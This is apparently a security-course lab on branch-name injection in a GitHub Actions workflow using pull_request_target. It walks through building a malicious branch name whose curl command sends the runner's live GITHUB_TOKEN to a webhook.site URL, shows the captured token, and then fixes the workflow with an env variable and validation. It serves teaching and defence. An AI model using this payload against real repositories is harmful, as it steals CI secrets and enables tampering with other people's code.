# Branch name injection (untrusted input in a `run:` step)

**What:** The `Format Check` workflow reads the pull request's **branch name**
(`pull_request.head.ref`) and drops it straight into a shell command using `${{ … }}`
interpolation:

```yaml
echo "${{ steps.pr_info.outputs.pr_head_ref }}" > ./format-request/pr_head_ref
```

GitHub Actions expands `${{ … }}` into the **script text before bash runs it**. If the branch
name contains shell metacharacters like `$( … )`, bash executes them as code.

**Risk:** An attacker never has to touch a single file. They simply **name their branch** with
a payload, open a pull request, and their code runs inside the target's CI — with the base
repo's secrets in scope, because the workflow uses `pull_request_target`.

> This is **OWASP CICD-SEC-4: Poisoned Pipeline Execution**, specifically the *expression
> injection* / *untrusted-input-in-`run`* class. It mirrors the real-world
> `microsoft/ai-discovery-agent` branch-name injection.

---

## Why this is different from running a malicious script

In the previous exercises the attacker edited a file the workflow executed. Here **no file is
modified at all** — the malicious code lives entirely in the *branch name*, which is metadata
GitHub hands to the workflow. Reviewers looking at the PR's *diff* see nothing suspicious.

The vulnerability is the combination of:

1. **Untrusted input** — `pull_request.head.ref` is fully attacker-controlled.
2. **`${{ }}` interpolation into a `run:` block** — the value becomes part of the script, not data.
3. **`pull_request_target`** — the run carries the base repo's write-scoped `GITHUB_TOKEN`.

---

## A note on branch names and shell metacharacters

Git branch names **cannot contain spaces** (and a few other characters), but they **can**
contain `$ ( ) { } | & . /`. Attackers reconstruct spaces using bash's `${IFS}` (Internal
Field Separator) variable, which expands to whitespace. That is how a "branch name" becomes a
full shell command without ever typing a space.

---

## Setup — before you start

Each participant needs **two separate GitHub accounts** for this exercise:

| Role | Purpose | Suggested naming |
|------|---------|-----------------|
| **Target** | Owns the repo being attacked; plays the maintainer | `yourname-target` |
| **Attacker** | Opens the malicious PR from a fork | `yourname-attacker` |

Create both accounts now if you have not already. Free accounts are fine for both.

---

## PHASE 1 — Target account: fork the exercise repo

Log in to GitHub as your **target** account.

### 1.1 Fork the source repository

1. Open the course repo: `https://github.com/cybersecuritytraining2-cmyk/Exercise-3-Branch-Name-Injection`
2. Click **Fork** → **Create fork**
3. GitHub creates your own copy: `https://github.com/<target-username>/Exercise-3-Branch-Name-Injection`

This is the repo you will attack and later fix. All your work during this exercise lives here.

### 1.2 Enable GitHub Actions on your fork

GitHub disables Actions on forks by default.

1. In your fork, go to **Settings → Actions → General**
2. Under *Actions permissions*, select **Allow all actions and reusable workflows**
3. Scroll to *Workflow permissions*, select **Read and write permissions**
4. Click **Save**

### 1.3 Authenticate the GitHub CLI (for the remediation phase later)

Open a terminal and log in as your **target** account:

```bash
gh auth login
```

Follow the prompts:
- **GitHub.com** (not Enterprise)
- **HTTPS**
- **Login with a web browser** → copy the one-time code, open the URL, paste the code, authorize

Confirm and clone your fork:

```bash
gh auth status
git clone https://github.com/<target-username>/Exercise-3-Branch-Name-Injection
cd Exercise-3-Branch-Name-Injection
```

---

## PHASE 2 — Attacker account: the malicious branch name

Open a **second terminal / private browser** and work as your **attacker** account.

> Tip: the attacker work is easiest from the command line because the payload branch name
> contains characters the GitHub web "create branch" box will not let you type.

### 2.1 Fork the target's repository

1. In an incognito window logged in as the attacker, open
   `https://github.com/<target-username>/Exercise-3-Branch-Name-Injection`
2. Click **Fork** → **Create fork** → `https://github.com/<attacker-username>/Exercise-3-Branch-Name-Injection`

### 2.2 Get a webhook URL to capture the token

1. Open [https://webhook.site](https://webhook.site) in the attacker window
2. Copy the UUID portion of your unique URL — e.g. from
   `https://webhook.site/1a2b3c4d-...` you want `1a2b3c4d-...`

### 2.3 Authenticate the attacker account and clone the fork

In the attacker terminal:

```bash
gh auth login        # log in as the ATTACKER account
gh auth status       # confirm
git clone https://github.com/<attacker-username>/Exercise-3-Branch-Name-Injection
cd Exercise-3-Branch-Name-Injection
```

### 2.4 Create the malicious branch — the entire payload is the branch name

The branch name below uses `$( … )` for command substitution and `${IFS}` in place of spaces.
When the target's workflow echoes the branch name, bash runs the embedded `curl`, sending the
runner user and the live `GITHUB_TOKEN` to your webhook.

Replace `YOUR-UUID` with your webhook.site UUID, then run:

```bash
BRANCH='dev$(curl${IFS}webhook.site/YOUR-UUID/$(whoami)/$GITHUB_TOKEN)'

git checkout -b "$BRANCH"
git commit --allow-empty -m "chore: request formatting"
git push origin "$BRANCH"
```

Notice you changed **no files** — the commit is empty. The attack is 100% in the branch name.

### 2.5 Open the pull request

1. In the attacker browser, go to your fork and click **Compare & pull request** for the new branch
2. Confirm the PR targets `<target-username>/Exercise-3-Branch-Name-Injection` — **not** the original course repo
3. Title: `Please run formatting` *(innocuous)*
4. Click **Create pull request**

The `Format Check` workflow fires automatically on PR open — no comment needed.

---

## PHASE 3 — Observe the attack execute

Switch to your **target account browser window**.

1. Go to your fork's **Actions** tab
2. The `Format Check` workflow has started — click it to watch live logs
3. Open the **Save format request data** step. Instead of finishing in milliseconds it hangs
   for a moment while the injected `curl` runs — the classic tell of branch-name injection.

Switch to **webhook.site** in the attacker window — you will see an incoming request whose path
contains the runner user and the live token:

```
GET /YOUR-UUID/runner/ghs_xxxxxxxxxxxxxxxxxxxxxxxxxxxx
```

That `ghs_…` is a real `GITHUB_TOKEN` with write scope on the **target's** repo, exfiltrated by
nothing more than a branch name.

> **Important:** `GITHUB_TOKEN` is ephemeral — GitHub revokes it the instant the run completes.
> To demonstrate impact (e.g. overwriting an image), the payload must use it *inside* the same
> job. The `whoami` / token capture above is enough to prove arbitrary code execution.

---

## PHASE 4 — Remediation

Switch back to the **target account**. You are the maintainer fixing the workflow.

```bash
cd Exercise-3-Branch-Name-Injection
gh auth switch   # select your target account if needed
```

The root cause is **untrusted input interpolated into a shell script**. The fix is to keep that
value out of the script text and pass it to bash as *data*, via an environment variable.

### Fix 1 — pass untrusted input through `env:`, never `${{ }}` in `run:`

```yaml
- name: Save format request data
  env:
    PR_HEAD_REF: ${{ steps.pr_info.outputs.pr_head_ref }}   # bound to a variable…
  run: |
    mkdir -p ./format-request
    echo "$PR_HEAD_REF" > ./format-request/pr_head_ref      # …used as data, never executed
```

With this change bash treats the branch name as a plain string — `$( … )` is written to the file
literally and never evaluated.

### Fix 2 — defence in depth

- **Validate the branch name** before use; reject anything outside `^[A-Za-z0-9._/-]+$`.
- **Avoid `pull_request_target`** for jobs that handle PR metadata. A plain `pull_request`
  trigger gets a read-only token, so even a successful injection has far less to steal.

### Apply and push the fix

Edit `.github/workflows/format-check.yml` with Fix 1, then:

```bash
git add .github/workflows/format-check.yml
git commit -m "Fix: bind PR head ref to an env var to prevent branch-name injection"
git push
```

Re-run the attack from the attacker account — webhook.site stays silent; the file now contains
the literal string `dev$(curl...)` instead of executing it.

---

## How the vulnerability works — summary

| Untrusted value placed in… | bash sees it as… | Result |
|----------------------------|------------------|--------|
| `${{ … }}` inside `run:` | part of the script | **Code execution** |
| an `env:` variable, used as `"$VAR"` | data | Safe |

The vulnerable workflow is the first row. The remediation moves it to the second.

---

## Discovery methods

- **Manual testing:** open a PR from a branch named `dev$(curl${IFS}webhook.site/UUID)` and watch
  the workflow run.
- **Code review:** search workflows for `${{ … }}` expansions of `github.head_ref`,
  `github.event.pull_request.head.ref`, `*.title`, or `*.body` used directly inside a `run:` block.
- **SAST:** *zizmor* (`template-injection`), *octoscan*, *CodeQL* Actions queries, and
  *StepSecurity* all flag untrusted expression interpolation in `run:` steps.
- **DAST / dynamic:** trigger the workflow with a payload branch name and observe the out-of-band
  callback (the runner reaching your collaborator URL).
